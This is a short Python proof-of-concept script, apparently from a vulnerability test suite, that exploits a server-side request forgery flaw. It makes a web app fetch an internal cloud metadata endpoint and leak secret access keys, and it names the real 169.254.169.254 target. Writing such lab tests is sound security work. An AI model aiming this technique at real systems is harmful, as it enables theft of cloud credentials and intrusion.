"""PoC V03 - SSRF (CWE-918). Reach an internal-only metadata service."""
import os
import sys
from urllib.parse import quote

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def run(base: str = BASE) -> bool:
    # Simulated cloud metadata endpoint (prod equivalent: 169.254.169.254).
    internal = f"{base}/internal/metadata"
    url = f"{base}/api/fetch?url={quote(internal)}"
    print(f"[V03] GET {url}")
    data = requests.get(url, timeout=5).json()
    body = data.get("body", "")
    print(f"[V03] server fetched internal resource -> {body[:200]}")
    ok = "SecretAccessKey" in body
    # Also show the real-world target is reachable by the raw fetcher.
    print(f"[V03] (prod target would be http://169.254.169.254/latest/meta-data/)")
    print(f"[V03] RESULT: {'VULNERABLE - internal creds leaked' if ok else 'blocked'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
